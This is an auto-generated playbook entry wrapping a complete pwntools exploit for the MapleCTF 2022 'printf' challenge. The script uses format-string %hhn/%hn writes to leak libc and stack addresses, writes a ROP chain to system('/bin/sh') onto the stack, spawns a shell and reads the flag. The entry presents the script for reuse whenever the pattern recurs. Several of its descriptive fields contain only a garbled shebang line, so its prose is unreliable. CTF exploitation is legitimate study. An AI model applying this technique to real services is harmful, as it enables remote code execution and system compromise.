# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D7572A3FB6F9D5D2`
> Repository: nobodyisnobody/write-ups
> Original path: MapleCTF.2022/pwn/printf/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/MapleCTF.2022/pwn/printf/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** MapleCTF.2022
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*-

## Concept

!/usr/bin/env python -*- coding: utf-8 -*-

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'error'

exe = ELF("./chal_patched")
libc = ELF("./libc-2.31.so")
ld = ELF("./ld-2.31.so")

host, port = "printf.ctf.maplebacon.org", "1337"

count = 0
while (True):
  print('count = '+str(count))
  if args.REMOTE:
    p = remote(host,port)
  else:
    p = process([exe.path])
  try:
    payload = '%c%c%c%c%'+str(0x54)+'c%hhn%17c%hhn.%13$p.%6$p.'
    p.sendline(payload)
    p.recvuntil('.',drop=True)
    libc.address = int(p.recvuntil('.',drop=True),16) - 0x24069
    stack = int(p.recvuntil('.',drop=True),16)
    payload = '%c%c%c%c%'+str(0x54)+'c%hhn%17c%hhn.%14$p.'
    p.sendline(payload)
    p.recvuntil('0x',timeout=3)
    print('ret2main OK.')
    print('libc base = '+hex(libc.address))
    print('stack leak = '+hex(stack))

    rop = ROP(libc)
    gadget_ret = rop.find_gadget(['ret'])[0]
    rop.call(libc.symbols['system'],[next(libc.search('/bin/sh'))])
    payload2 = p64(gadget_ret)+rop.chain()
    for i in range(len(payload2)):
      print('writing byte '+str(i))
      stack_dst = stack+0xc8+i
      low1 = stack_dst & 0xffff
      payload = '%c%c%c%c%'+str(0x54)+'c%hhn%17c%hhn'+'%'+str(low1-0x69)+'c'+'%15$hn'
      p.sendline(payload)
      value = u8(payload2[i:i+1])
      payload = '%c%c%c%c%'+str(0x54)+'c%hhn%17c%hhn'+'%'+str((0x100-0x69)+value)+'c'+'%43$hhn'
      p.sendline(payload)

    gadget = libc.address + 0x0000000000024242 # add rsp, 0x98 ; ret
    low1 = gadget & 0xffff
    print('Trying rop exec')
    payload = '%c%c%c%c%'+str(0x54)+'c%hhn%'+str(low1 - 0x58)+'c%hnTOTO'
    p.sendline(payload)
    p.recvuntil('TOTO',drop=True)
    print('TOTO Ok')
    p.sendline('id')
    p.recvuntil('uid', timeout=3)
    p.sendline('id;cat flag*')
    break
  except:
    p.close()
    count +=1
    continue

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `MapleCTF.2022/pwn/printf/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/MapleCTF.2022/pwn/printf/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
